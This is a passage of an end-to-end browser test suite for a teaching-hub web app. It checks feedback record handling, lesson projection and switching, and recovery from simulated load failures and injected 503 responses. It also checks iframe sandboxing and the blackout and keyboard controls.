        lesson_id: derivedLessonId,
        status: 'open',
        addressed_by: null,
        lesson_content_sha256: contAddrFb.lesson_content_sha256,
        expected_lesson_id_source: 'slot_derived'
      },
      {
        id: contAddrFb.id,
        course_id: 'CALC1',
        scope: 'lesson',
        lesson_id: derivedLessonId,
        status: 'open'
      }
    ]) {
      const r = await fetch(`${baseUrl}/api/feedback`, {
        method: 'POST',
        headers: sameOrigin,
        body: JSON.stringify(staleReq)
      });
      assert.equal(r.status, 409, `Expected 409 for stale/omitted request ${JSON.stringify(staleReq)}, got ${r.status}`);
    }
    const opsAfterAllStale = await (await fetch(`${baseUrl}/api/operations`)).json();
    const byId2 = Object.fromEntries(opsAfterAllStale.operations.feedback.map((e) => [e.id, e]));
    assert.equal(byId2[contOpenFb.id].status, 'open');
    assert.equal(byId2[contOpenFb.id].addressed_by, undefined);
    assert.equal(byId2[contAddrFb.id].status, 'addressed');
    assert.equal(byId2[contAddrFb.id].addressed_by, 'orig_continuity_evidence.pdf');

    // Close locked modal, reload -> check new UI Ops & QA renders prior-slot feedback strictly read-only!
    await chrome.client.evaluate(`document.getElementById('fbcancel')?.click()`);
    await waitUntil(`!document.getElementById('fbmodal')?.classList.contains('show')`);
    await navigateAndWait(chrome.client, `${baseUrl}/?view=ops`);
    await waitUntil(`(document.querySelector('.opcard[data-lesson-id="${derivedLessonId}"]')?.textContent || '').includes('Derivatives')`);

    // Switch #ops-feedback-section to "全部" so both open and addressed historical Continuity records are visible.
    await chrome.client.evaluate(`(() => {
      const btns = Array.from(document.querySelectorAll('#ops-feedback-section .ops-fb-tools button'));
      const allBtn = btns.find((b) => (b.textContent || '').includes('全部'));
      allBtn?.click();
    })()`);
    await waitUntil(`Boolean(document.querySelector('#ops-feedback-section .fb-entry[data-fb-id="${contAddrFb.id}"]'))`);
    const newUiOpsReadonly = await chrome.client.evaluate(`(() => {
      const inspect = (id) => {
        const el = document.querySelector('#ops-feedback-section .fb-entry[data-fb-id="' + id + '"]');
        return el ? {
          priorReadonly: el.getAttribute('data-prior-readonly'),
          buttonCount: el.querySelectorAll('button').length,
          text: el.textContent || ''
        } : null;
      };
      return {
        contOpen: inspect(${JSON.stringify(contOpenFb.id)}),
        contAddr: inspect(${JSON.stringify(contAddrFb.id)}),
        courseFb: inspect(${JSON.stringify(courseFbId)})
      };
    })()`);
    assert.equal(newUiOpsReadonly.contOpen?.priorReadonly, '1');
    assert.equal(newUiOpsReadonly.contOpen?.buttonCount, 0, 'New UI Prep & QA must render prior-slot open feedback read-only with 0 buttons');
    assert.ok(newUiOpsReadonly.contOpen?.text.includes('调课前历史（只读）'));
    assert.equal(newUiOpsReadonly.contAddr?.priorReadonly, '1');
    assert.equal(newUiOpsReadonly.contAddr?.buttonCount, 0, 'New UI Prep & QA must render prior-slot addressed feedback read-only with 0 buttons');
    assert.ok(newUiOpsReadonly.contAddr?.text.includes('orig_continuity_evidence.pdf'));
    assert.equal(newUiOpsReadonly.courseFb?.priorReadonly, null);
    assert.ok(newUiOpsReadonly.courseFb?.buttonCount > 0, 'Course-level feedback must remain editable in Prep & QA');

    // Open new Derivatives lesson modal: verify #modal-history-records preserves evidence read-only, and new Derivatives feedback updates cleanly!
    await chrome.client.evaluate(`(() => {
      const btns = Array.from(document.querySelectorAll('.opcard[data-lesson-id="${derivedLessonId}"] .opact button'));
      btns[btns.length - 1]?.click();
    })()`);
    await waitUntil(`document.getElementById('fbmodal')?.classList.contains('show')`);
    const newUiModalHistory = await chrome.client.evaluate(`(() => {
      const box = document.getElementById('modal-history-records');
      if (box) box.open = true;
      return {
        hidden: Boolean(box?.hidden),
        buttonCount: box ? box.querySelectorAll('button,select').length : -1,
        text: box?.textContent || ''
      };
    })()`);
    assert.equal(newUiModalHistory.hidden, false);
    assert.equal(newUiModalHistory.buttonCount, 0);
    assert.ok(newUiModalHistory.text.includes('orig_continuity_evidence.pdf'));

    await chrome.client.evaluate(`(() => {
      document.getElementById('fbactual').value = 'Derivatives current feedback';
      document.getElementById('fbsave')?.click();
    })()`);
    await waitUntil(`(document.getElementById('fbcurrent')?.textContent || '').includes('Derivatives current feedback')`);
    await chrome.client.evaluate(`document.querySelector('#fbcurrent .fb-entry button.soft')?.click()`);
    await waitUntil(`document.getElementById('feedbackaction')?.classList.contains('show')`);
    await chrome.client.evaluate(`(() => {
      document.getElementById('feedbackactionvalue').value = 'deriv_v2.pdf';
      document.getElementById('feedbackactionconfirm')?.click();
    })()`);
    await waitUntil(`(document.getElementById('fbcurrent')?.textContent || '').includes('deriv_v2.pdf')`);
    await chrome.client.evaluate(`document.getElementById('fbcancel')?.click()`);
    await waitUntil(`!document.getElementById('fbmodal')?.classList.contains('show')`);

    const opsWithDeriv = await (await fetch(`${baseUrl}/api/operations`)).json();
    const derivFb = opsWithDeriv.operations.feedback.find(
      (e) => e.scope === 'lesson' && e.misconception === 'Derivatives current feedback'
    );
    assert.ok(derivFb && derivFb.status === 'addressed' && derivFb.addressed_by === 'deriv_v2.pdf');

    // Course-level feedback updates cleanly via #gfmodal!
    await chrome.client.evaluate(`document.getElementById('gf-menu-trigger')?.click()`);
    await waitUntil(`Boolean(document.querySelector('.popover [data-gf-course="CALC1"]'))`);
    await chrome.client.evaluate(`document.querySelector('.popover [data-gf-course="CALC1"]')?.click()`);
    await waitUntil(`document.getElementById('gfmodal')?.classList.contains('show') && Boolean(document.querySelector('#gfexisting .gfitem[data-gf-id="${courseFbId}"] button.soft'))`);
    await chrome.client.evaluate(`document.querySelector('#gfexisting .gfitem[data-gf-id="${courseFbId}"] button.soft')?.click()`);
    await waitUntil(`document.getElementById('feedbackaction')?.classList.contains('show')`);
    await chrome.client.evaluate(`(() => {
      document.getElementById('feedbackactionvalue').value = 'course_rule_ev';
      document.getElementById('feedbackactionconfirm')?.click();
    })()`);
    await waitUntil(`(document.getElementById('gfexisting')?.textContent || '').includes('course_rule_ev')`);

    // Final backend ledger check: historical Continuity entries & evidence remained 100% untouched while current Derivatives & course feedback updated!
    const opsFinal = await (await fetch(`${baseUrl}/api/operations`)).json();
    const byIdFinal = Object.fromEntries(opsFinal.operations.feedback.map((e) => [e.id, e]));
    assert.equal(byIdFinal[contOpenFb.id].status, 'open');
    assert.equal(byIdFinal[contOpenFb.id].addressed_by, undefined);
    assert.equal(byIdFinal[contAddrFb.id].status, 'addressed');
    assert.equal(byIdFinal[contAddrFb.id].addressed_by, 'orig_continuity_evidence.pdf');
    assert.equal(byIdFinal[derivFb.id].status, 'addressed');
    assert.equal(byIdFinal[courseFbId].status, 'addressed');

    const unexpectedErrors = pageErrors.filter((raw) => {
      try {
        const parsed = JSON.parse(raw);
        return !(
          parsed &&
          parsed.source === 'network' &&
          typeof parsed.text === 'string' &&
          parsed.text.includes('409') &&
          typeof parsed.url === 'string' &&
          parsed.url.endsWith('/api/feedback')
        );
      } catch (_) {
        return true;
      }
    });
    assert.equal(pageErrors.length - unexpectedErrors.length, 1, 'Expected exactly 1 intentional 409 Conflict network log from stale modal Decline test');
    assert.deepEqual(unexpectedErrors, [], `Expected 0 unexpected errors in Step 3 R3 E2E, got: ${unexpectedErrors.join('; ')}`);
  });
});

test('Real Chrome E2E (Step 4): 1:1 Projection cover, course tabs, Start/Home Paused-Resume HUD, Folder safety, Calendar locate, and AB U1 demo deck', async () => {
  await withCleanup(async (register) => {
    const hub = await startTeachingHub(['serve', '--demo', '--port', '0']);
    register(() => hub.stop());
    const chrome = await launchChrome();
    register(() => chrome.stop());

    const pageErrors = [];
    let allowInjectedStage503 = false;
    chrome.client.on('Runtime.exceptionThrown', (params) => {
      pageErrors.push(JSON.stringify(params.exceptionDetails || params));
    });
    chrome.client.on('Log.entryAdded', (params) => {
      if (params.entry && params.entry.level === 'error') {
        const entryUrl = String(params.entry.url || '');
        const entryText = String(params.entry.text || '');
        if (allowInjectedStage503 && entryUrl.includes(`127.0.0.1:${hub.stagePort}/s/`) && entryText.includes('503')) {
          return;
        }
        pageErrors.push(JSON.stringify(params.entry));
      }
    });

    const baseUrl = `http://127.0.0.1:${hub.hubPort}`;
    const waitUntil = async (expr, timeoutMs = 6000) => {
      const start = Date.now();
      let last;
      while (Date.now() - start < timeoutMs) {
        last = await chrome.client.evaluate(expr);
        if (last) return last;
        await sleep(80);
      }
      throw new Error(`Timed out waiting for condition: ${expr} (last=${JSON.stringify(last)})`);
    };

    await navigateAndWait(chrome.client, `${baseUrl}/projection`);
    await waitUntil(`document.querySelectorAll('#lesson-directory .lesson-item').length >= 4 && document.querySelectorAll('#course-track .course-tab').length >= 3`);

    // 1. Initial all-history cover state: idle badge, 0 stage-frame, course tabs with ready counts.
    const initCover = await chrome.client.evaluate(`({
      status: document.getElementById('cover-status-badge')?.getAttribute('data-state'),
      hasFrame: Boolean(document.getElementById('stage-frame')),
      startDisabled: Boolean(document.getElementById('btn-start')?.disabled),
      courseTabCount: document.querySelectorAll('#course-track .course-tab').length,
      lessonCount: document.querySelectorAll('#lesson-directory .lesson-item').length
    })`);
    assert.equal(initCover.status, 'idle');
    assert.equal(initCover.hasFrame, false);
    assert.equal(initCover.startDisabled, true);
    assert.ok(initCover.courseTabCount >= 3);
    assert.ok(initCover.lessonCount >= 4);

    // 2. Course switcher filters directory to CALC1 and back to All cleanly.
    await chrome.client.evaluate(`document.querySelector('#course-track .course-tab[data-course-tab="CALC1"]')?.click()`);
    const calcOnly = await waitUntil(`(() => {
      const items = Array.from(document.querySelectorAll('#lesson-directory .lesson-item'));
      return items.length > 0 && items.every(b => b.dataset.courseId === 'CALC1') ? items.length : null;
    })()`);
    assert.ok(calcOnly >= 2);
    await chrome.client.evaluate(`document.querySelector('#course-track .course-tab[data-course-tab=""]')?.click()`);
    await waitUntil(`document.querySelectorAll('#lesson-directory .lesson-item').length === ${initCover.lessonCount}`);

    // 3. Select CALC1-L01 -> ready badge, roadmap topic pills, strict sandbox="" static_only AB U1 deck, verified handout, Folder default-off popover.
    await chrome.client.evaluate(`document.querySelector('#lesson-directory .lesson-item[data-lesson-id="CALC1-L01"]')?.click()`);
    await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'ready' && !document.getElementById('btn-start')?.disabled && document.getElementById('stage-frame')?.getAttribute('data-lesson-key') === 'CALC1::CALC1-L01'`);
    const readyState = await chrome.client.evaluate(`({
      status: document.getElementById('cover-status-badge')?.getAttribute('data-state'),
      roadmap: document.getElementById('cover-roadmap')?.textContent || '',
      subtitle: document.getElementById('active-lesson-subtitle')?.textContent || '',
      startDisabled: Boolean(document.getElementById('btn-start')?.disabled),
      handoutDisabled: Boolean(document.getElementById('btn-handout')?.disabled),
      calHref: document.getElementById('btn-calendar')?.getAttribute('href') || '',
      sandbox: document.getElementById('stage-frame')?.getAttribute('sandbox'),
      stageSrc: document.getElementById('stage-frame')?.getAttribute('src') || '',
      hostOpacityOnCover: getComputedStyle(document.getElementById('stage-host')).opacity,
      hostPointerOnCover: getComputedStyle(document.getElementById('stage-host')).pointerEvents
    })`);
    assert.equal(readyState.status, 'ready');
    assert.ok(readyState.roadmap.includes('K1–K7') && readyState.roadmap.includes('Q1–Q7'));
    assert.ok(readyState.roadmap.includes('1.1') && readyState.roadmap.includes('1.2'));
    assert.ok(readyState.subtitle.includes('16'));
    assert.equal(readyState.hostOpacityOnCover, '0', 'Cover must stay pure (no visible half-page iframe under hero)');
    assert.equal(readyState.hostPointerOnCover, 'none');
    assert.equal(readyState.startDisabled, false);
    assert.equal(readyState.handoutDisabled, false);
    assert.equal(readyState.calHref, '/?view=day&date=2026-09-07');
    assert.equal(readyState.sandbox, '');
    const deckHtml = await (await fetch(readyState.stageSrc)).text();
    assert.ok(deckHtml.includes('Continuity at a Point and on an Interval'));
    assert.ok(deckHtml.includes('KaTeX_Main'));
    assert.ok(deckHtml.includes('data-key="Q7c"'));
    assert.ok(deckHtml.includes('data:image/svg+xml;base64,'));
    assert.equal(deckHtml.toLowerCase().includes('<script'), false);
    // P1-2: Real R3 Q4 jump discontinuity at x=0 left limit = 2, right limit = -1, f(0) = -1.
    assert.ok(deckHtml.includes('\\lim\\limits_{x\\to0^-}f(x)=2'));
    assert.ok(deckHtml.includes('\\lim\\limits_{x\\to0^+}f(x)=-1'));
    assert.equal(deckHtml.includes('\\lim\\limits_{x\\to0^+}f(x)=1'), false);

    // 3b. Step 4 R2 P1-1: switching to PHYS1-L01 with an artificially delayed response must IMMEDIATELY unmount
    // the previous Calculus deck, keep Start/Enter blocked until Physics is confirmed ready, and stay on Physics
    // error state (never falling back to Calculus) if Physics fails to load.
    await chrome.client.evaluate(`(() => {
      window.__thOrigFetch = window.fetch.bind(window);
      window.__thSelectGate = null;
      window.__thSelectMode = 'delay';
      window.fetch = function(input, init) {
        const url = typeof input === 'string' ? input : (input && input.url) || '';
        if (url.includes('/api/projection/session/select') && window.__thSelectMode !== 'pass') {
          const mode = window.__thSelectMode;
          const orig = window.__thOrigFetch;
          return new Promise((resolve, reject) => {
            window.__thSelectGate = () => {
              if (mode === 'fail') {
                reject(new Error('Simulated physics deck timeout'));
              } else {
                orig(input, init).then(resolve, reject);
              }
            };
          });
        }
        return window.__thOrigFetch(input, init);
      };
      document.querySelector('#lesson-directory .lesson-item[data-lesson-id="PHYS1-L01"]')?.click();
    })()`);
    await waitUntil(`typeof window.__thSelectGate === 'function'`);
    const midDelay = await chrome.client.evaluate(`(() => {
      // Attempt BOTH clicking Start and pressing Enter while Physics is still loading.
      document.getElementById('btn-start')?.click();
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
      return {
        eyebrow: document.getElementById('cover-eyebrow')?.textContent || '',
        title: document.getElementById('active-lesson-title')?.textContent || '',
        status: document.getElementById('cover-status-badge')?.getAttribute('data-state'),
        hasFrame: Boolean(document.getElementById('stage-frame')),
        startDisabled: Boolean(document.getElementById('btn-start')?.disabled),
        inStagePresent: document.body.classList.contains('stage-present')
      };
    })()`);
    assert.ok(midDelay.eyebrow.includes('PHYSICS I') && midDelay.title.includes('Kinematics'));
    assert.equal(midDelay.status, 'loading');
    assert.equal(midDelay.hasFrame, false, 'Previous Calculus iframe must be unmounted immediately on lesson switch');
    assert.equal(midDelay.startDisabled, true, 'Start button must be disabled until newly selected deck is ready');
    assert.equal(midDelay.inStagePresent, false, 'Start/Enter must NOT enter stage with stale Calculus deck');

    // Release delayed Physics response -> becomes ready -> Enter enters stage showing Physics (never Calculus).
    await chrome.client.evaluate(`(() => { window.__thSelectMode = 'pass'; window.__thSelectGate(); })()`);
    await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'ready' && !document.getElementById('btn-start')?.disabled && document.getElementById('stage-frame')?.getAttribute('data-lesson-key') === 'PHYS1::PHYS1-L01'`);
    const physReady = await chrome.client.evaluate(`(() => {
      document.body.focus();
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
      return {
        inStagePresent: document.body.classList.contains('stage-present'),
        frameLesson: document.getElementById('stage-frame')?.getAttribute('data-lesson-key') || '',
        stageSrc: document.getElementById('stage-frame')?.getAttribute('src') || ''
      };
    })()`);
    assert.equal(physReady.inStagePresent, true);
    assert.equal(physReady.frameLesson, 'PHYS1::PHYS1-L01');
    const physDeckHtml = await (await fetch(physReady.stageSrc)).text();
    assert.ok(physDeckHtml.includes('Physics Kinematics Deck'));
    assert.equal(physDeckHtml.includes('Continuity at a Point'), false);
    await chrome.client.evaluate(`document.getElementById('thHomeBtn')?.click()`);
    await waitUntil(`!document.body.classList.contains('stage-present')`);

    // Switch back to CALC1-L01 (ready), then switch to PHYS1-L01 with a failing select response -> must remain on Physics error state, NEVER falling back to Calculus!
    await chrome.client.evaluate(`document.querySelector('#lesson-directory .lesson-item[data-lesson-id="CALC1-L01"]')?.click()`);
    await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'ready' && document.getElementById('stage-frame')?.getAttribute('data-lesson-key') === 'CALC1::CALC1-L01'`);
    await chrome.client.evaluate(`(() => {
      window.__thSelectGate = null;
      window.__thSelectMode = 'fail';
      document.querySelector('#lesson-directory .lesson-item[data-lesson-id="PHYS1-L01"]')?.click();
    })()`);
    await waitUntil(`typeof window.__thSelectGate === 'function'`);
    await chrome.client.evaluate(`(() => { window.__thSelectMode = 'pass'; window.__thSelectGate(); })()`);
    await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'error'`);
    const failState = await chrome.client.evaluate(`(() => {
      window.fetch = window.__thOrigFetch;
      document.getElementById('btn-start')?.click();
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
      return {
        eyebrow: document.getElementById('cover-eyebrow')?.textContent || '',
        title: document.getElementById('active-lesson-title')?.textContent || '',
        status: document.getElementById('cover-status-badge')?.getAttribute('data-state'),
        hasFrame: Boolean(document.getElementById('stage-frame')),
        startDisabled: Boolean(document.getElementById('btn-start')?.disabled),
        inStagePresent: document.body.classList.contains('stage-present'),
        emptyText: document.getElementById('empty-stage')?.textContent || ''
      };
    })()`);
    assert.ok(failState.eyebrow.includes('PHYSICS I') && failState.title.includes('Kinematics'), 'Failure must stay on Physics lesson, not fall back to Calculus');
    assert.equal(failState.status, 'error');
    assert.equal(failState.hasFrame, false);
    assert.equal(failState.startDisabled, true);
    assert.equal(failState.inStagePresent, false);
    assert.ok(failState.emptyText.includes('Simulated physics deck timeout'));

    // 3c. Step 4 R3 P1: Real Chrome CDP Fetch injection where session/select SUCCEEDS (200)
    //     but the stage deck document returns HTTP 503 (tested at BOTH Request stage and Response stage!).
    //     iframe.onload MUST NOT falsely mark ready; Start & Enter must stay blocked; retryable error shown;
    //     after recovery, Retry loads ONLY Physics (never falling back to Calculus) with strict sandbox="".
    await chrome.client.evaluate(`document.querySelector('#lesson-directory .lesson-item[data-lesson-id="CALC1-L01"]')?.click()`);
    await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'ready' && !document.getElementById('btn-start')?.disabled && document.getElementById('stage-frame')?.getAttribute('data-lesson-key') === 'CALC1::CALC1-L01'`);

    let cdpStage503Mode = 'off';
    const onFetchPaused = (params) => {
      if (cdpStage503Mode === 'request' || cdpStage503Mode === 'response') {
        chrome.client.send('Fetch.fulfillRequest', {
          requestId: params.requestId,
          responseCode: 503,
          responseHeaders: [{ name: 'Content-Type', value: 'text/html; charset=utf-8' }],
          body: Buffer.from('<!doctype html><html><body><h1>503 Service Unavailable</h1></body></html>').toString('base64')
        }).catch(() => {});
      } else {
        chrome.client.send('Fetch.continueRequest', { requestId: params.requestId }).catch(() => {});
      }
    };
    chrome.client.on('Fetch.requestPaused', onFetchPaused);
    try {
      // (a) Request-stage 503 on stage document after select succeeds.
      allowInjectedStage503 = true;
      cdpStage503Mode = 'request';
      await chrome.client.send('Fetch.enable', {
        patterns: [{ urlPattern: `http://127.0.0.1:${hub.stagePort}/s/*`, requestStage: 'Request' }]
      });
      await chrome.client.evaluate(`document.querySelector('#lesson-directory .lesson-item[data-lesson-id="PHYS1-L01"]')?.click()`);
      await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'error'`);
      const stage503Req = await chrome.client.evaluate(`(() => {
        document.getElementById('btn-start')?.click();
        document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
        return {
          eyebrow: document.getElementById('cover-eyebrow')?.textContent || '',
          title: document.getElementById('active-lesson-title')?.textContent || '',
          status: document.getElementById('cover-status-badge')?.getAttribute('data-state'),
          hasFrame: Boolean(document.getElementById('stage-frame')),
          startDisabled: Boolean(document.getElementById('btn-start')?.disabled),
          inStagePresent: document.body.classList.contains('stage-present'),
          retryVisible: getComputedStyle(document.getElementById('empty-actions')).display !== 'none'
        };
      })()`);
      assert.ok(stage503Req.eyebrow.includes('PHYSICS I') && stage503Req.title.includes('Kinematics'));
      assert.equal(stage503Req.status, 'error');
      assert.equal(stage503Req.hasFrame, false, '503 stage iframe must be torn down, never treated as ready');
      assert.equal(stage503Req.startDisabled, true);
      assert.equal(stage503Req.inStagePresent, false, 'Start/Enter must NOT enter stage on HTTP 503 deck');
      assert.equal(stage503Req.retryVisible, true, 'Retry action must be visible on delivery failure');

      // (b) Response-stage 503 (stage_server returns 200, wire response rewritten to 503 before Chrome renders it).
      cdpStage503Mode = 'response';
      await chrome.client.send('Fetch.enable', {
        patterns: [{ urlPattern: `http://127.0.0.1:${hub.stagePort}/s/*`, requestStage: 'Response' }]
      });
      await chrome.client.evaluate(`document.getElementById('btn-stage-retry')?.click()`);
      await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'error' && document.getElementById('empty-stage')?.textContent.includes('DELIVERED_BODY_MISMATCH')`);
      const stage503Resp = await chrome.client.evaluate(`(() => {
        document.getElementById('btn-start')?.click();
        document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
        return {
          eyebrow: document.getElementById('cover-eyebrow')?.textContent || '',
          title: document.getElementById('active-lesson-title')?.textContent || '',
          hasFrame: Boolean(document.getElementById('stage-frame')),
          startDisabled: Boolean(document.getElementById('btn-start')?.disabled),
          inStagePresent: document.body.classList.contains('stage-present'),
          retryVisible: getComputedStyle(document.getElementById('empty-actions')).display !== 'none'
        };
      })()`);
      assert.ok(stage503Resp.eyebrow.includes('PHYSICS I') && stage503Resp.title.includes('Kinematics'));
      assert.equal(stage503Resp.hasFrame, false);
      assert.equal(stage503Resp.startDisabled, true);
      assert.equal(stage503Resp.inStagePresent, false);
      assert.equal(stage503Resp.retryVisible, true);

      // (c) Recover (disable 503 injection) and click Retry -> loads ONLY Physics with strict sandbox="".
      cdpStage503Mode = 'off';
      await chrome.client.send('Fetch.disable');
      allowInjectedStage503 = false;
      await chrome.client.evaluate(`document.getElementById('btn-stage-retry')?.click()`);
      await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'ready' && !document.getElementById('btn-start')?.disabled && document.getElementById('stage-frame')?.getAttribute('data-lesson-key') === 'PHYS1::PHYS1-L01'`);
      const recovered = await chrome.client.evaluate(`(() => {
        document.body.focus();
        document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
        return {
          inStagePresent: document.body.classList.contains('stage-present'),
          frameLesson: document.getElementById('stage-frame')?.getAttribute('data-lesson-key') || '',
          sandbox: document.getElementById('stage-frame')?.getAttribute('sandbox'),
          stageSrc: document.getElementById('stage-frame')?.getAttribute('src') || ''
        };
      })()`);
      assert.equal(recovered.inStagePresent, true);
      assert.equal(recovered.frameLesson, 'PHYS1::PHYS1-L01');
      assert.equal(recovered.sandbox, '', 'Iframe sandbox="" isolation must not be relaxed');
      const recoveredHtml = await (await fetch(recovered.stageSrc)).text();
      assert.ok(recoveredHtml.includes('Physics Kinematics Deck'));
      assert.ok(recoveredHtml.includes('KaTeX_Main'));
      assert.ok(recoveredHtml.includes('data:image/svg+xml;base64,'));
      assert.equal(recoveredHtml.includes('Continuity at a Point'), false);
      const physHandoutBtnDisabled = await chrome.client.evaluate(`Boolean(document.getElementById('btn-handout')?.disabled)`);
      assert.equal(physHandoutBtnDisabled, false, 'PHYS1-L01 Worksheet button must be enabled with verified grant');
      const physPdfResp = await fetch(`${baseUrl}/api/projection/handout?course_id=PHYS1&lesson_id=PHYS1-L01`);
      assert.equal(physPdfResp.status, 200);
      assert.ok((await physPdfResp.text()).startsWith('%PDF-'));
      await chrome.client.evaluate(`document.getElementById('thHomeBtn')?.click()`);
      await waitUntil(`!document.body.classList.contains('stage-present')`);
    } finally {
      cdpStage503Mode = 'off';
      allowInjectedStage503 = false;
      await chrome.client.send('Fetch.disable').catch(() => {});
    }

    // Re-select CALC1-L01 cleanly for Folder/Start/Home/EN/Calendar assertions.
    await chrome.client.evaluate(`document.querySelector('#lesson-directory .lesson-item[data-lesson-id="CALC1-L01"]')?.click()`);
    await waitUntil(`document.getElementById('cover-status-badge')?.getAttribute('data-state') === 'ready' && !document.getElementById('btn-start')?.disabled && document.getElementById('stage-frame')?.getAttribute('data-lesson-key') === 'CALC1::CALC1-L01'`);

    // Check Folder popover respects allow_local_file_actions=false default-off security.
    await chrome.client.evaluate(`document.getElementById('btn-folder')?.click()`);
    await waitUntil(`document.getElementById('folder-popover')?.classList.contains('open')`);
    const folderInfo = await chrome.client.evaluate(`({
      deckText: document.getElementById('folder-deck-val')?.textContent || '',
      hoText: document.getElementById('folder-handout-val')?.textContent || '',
      revealDisplay: document.getElementById('btn-folder-reveal')?.style.display || '',
      noteText: document.getElementById('folder-policy-note')?.textContent || ''
    })`);
    assert.ok(folderInfo.deckText.includes('deck.html'));
    assert.ok(folderInfo.hoText.includes('CALC1-L01_Limits_Student.pdf'));
    assert.equal(folderInfo.revealDisplay, 'none', 'Local reveal button must stay hidden when allow_local_file_actions=false');
    assert.ok(folderInfo.noteText.includes('/api/reveal'));
    await chrome.client.evaluate(`document.getElementById('btn-folder-close')?.click()`);
    await waitUntil(`!document.getElementById('folder-popover')?.classList.contains('open')`);

    // 4. Start lesson -> Immersive Stage Mode with floating #thHomeBtn HUD -> P1-2 Blackout (B/Esc/button/click) -> Home (H/click) returns to Cover in Paused/Resume state!
    const coverFooterState = await chrome.client.evaluate(`(() => {
      const caps = Array.from(document.querySelectorAll('#cover-footer .kb-cap')).map(el => el.textContent.trim());
      return { caps, text: document.getElementById('cover-footer')?.textContent || '' };
    })()`);
    assert.deepEqual(coverFooterState.caps, ['F', '↵', '↑ ↓', 'H', 'B', 'Esc'], 'Cover footer must only advertise implemented Web-shell shortcuts');
    assert.equal(coverFooterState.caps.includes('Space'), false, 'Unimplemented Space shortcut must not be advertised');
    assert.equal(coverFooterState.caps.includes('T'), false, 'Unimplemented T shortcut must not be advertised');

    await chrome.client.evaluate(`document.getElementById('btn-start')?.click()`);
    await waitUntil(`document.body.classList.contains('stage-present')`);
    const stageHudState = await chrome.client.evaluate(`(() => {
      const f = document.getElementById('stage-frame');
      const r = f ? f.getBoundingClientRect() : { width: 0, height: 0 };
      const hb = document.getElementById('thHomeBtn');
      const hr = hb ? hb.getBoundingClientRect() : { width: 0, height: 0 };
      return { w: r.width, h: r.height, homeVisible: hr.width > 0 && hr.height > 0, sandbox: f ? f.getAttribute('sandbox') : null };
    })()`);
    assert.ok(stageHudState.w >= 700 && stageHudState.h >= 400, `Expected full-viewport stage iframe, got ${JSON.stringify(stageHudState)}`);
    assert.equal(stageHudState.homeVisible, true, 'Floating #thHomeBtn must be visible in Stage Present mode');
    assert.equal(stageHudState.sandbox, '', 'Iframe sandbox="" isolation must remain strict');

    // Step 4 R5 P1-2: Pressing B in Stage Present must raise full-viewport opaque blackout curtain covering #stage-frame without relaxing sandbox="".
    await chrome.client.evaluate(`document.dispatchEvent(new KeyboardEvent('keydown', { key: 'b', bubbles: true, cancelable: true }))`);
    await waitUntil(`document.body.classList.contains('stage-blackout')`);
    const blackoutOn = await chrome.client.evaluate(`(() => {
      const c = document.getElementById('stage-blackout');
      const f = document.getElementById('stage-frame');
      const host = document.getElementById('stage-host');
      const cr = c ? c.getBoundingClientRect() : { width: 0, height: 0 };
      const fr = f ? f.getBoundingClientRect() : { width: 0, height: 0 };
      const cs = c ? getComputedStyle(c) : null;
      const hs = host ? getComputedStyle(host) : null;
      const hitTop = document.elementFromPoint(Math.floor(window.innerWidth / 2), Math.floor(window.innerHeight / 2));
      return {
        bodyBlackout: document.body.classList.contains('stage-blackout'),
        inStagePresent: document.body.classList.contains('stage-present'),
        display: cs ? cs.display : '',
        opacity: cs ? cs.opacity : '',
        bg: cs ? cs.backgroundColor : '',
        curtainZ: cs ? Number(cs.zIndex) : 0,
        hostZ: hs ? Number(hs.zIndex) : 0,
        coversFrame: cr.width >= fr.width && cr.height >= fr.height && cr.width >= 700 && cr.height >= 400,
        centerHitInsideCurtain: Boolean(c && hitTop && (hitTop === c || c.contains(hitTop))),
        ariaHidden: c ? c.getAttribute('aria-hidden') : null,
        sandbox: f ? f.getAttribute('sandbox') : null
      };
    })()`);
    assert.equal(blackoutOn.bodyBlackout, true);
    assert.equal(blackoutOn.inStagePresent, true);
    assert.equal(blackoutOn.display, 'flex');
    assert.equal(blackoutOn.opacity, '1');
    assert.ok(blackoutOn.curtainZ > blackoutOn.hostZ, `Expected blackout zIndex (${blackoutOn.curtainZ}) > stage-host zIndex (${blackoutOn.hostZ})`);
    assert.equal(blackoutOn.coversFrame, true, 'Blackout curtain must completely cover #stage-frame');
    assert.equal(blackoutOn.centerHitInsideCurtain, true, 'Center viewport hit-test must land on #stage-blackout curtain, obscuring #stage-frame');
    assert.equal(blackoutOn.ariaHidden, 'false');
    assert.equal(blackoutOn.sandbox, '', 'Blackout must not relax iframe sandbox=""');

    // Esc clears blackout without exiting Stage Present.
    await chrome.client.evaluate(`document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true, cancelable: true }))`);
    await waitUntil(`!document.body.classList.contains('stage-blackout')`);
    const afterEsc = await chrome.client.evaluate(`({
      blackout: document.body.classList.contains('stage-blackout'),
      inStagePresent: document.body.classList.contains('stage-present'),
      ariaHidden: document.getElementById('stage-blackout')?.getAttribute('aria-hidden')
    })`);
    assert.equal(afterEsc.blackout, false);
    assert.equal(afterEsc.inStagePresent, true);
    assert.equal(afterEsc.ariaHidden, 'true');

    // HUD Blackout button toggles curtain on, clicking curtain dismisses it.
    await chrome.client.evaluate(`document.getElementById('btn-stage-blackout')?.click()`);
    await waitUntil(`document.body.classList.contains('stage-blackout')`);
    await chrome.client.evaluate(`document.getElementById('stage-blackout')?.click()`);
    await waitUntil(`!document.body.classList.contains('stage-blackout')`);

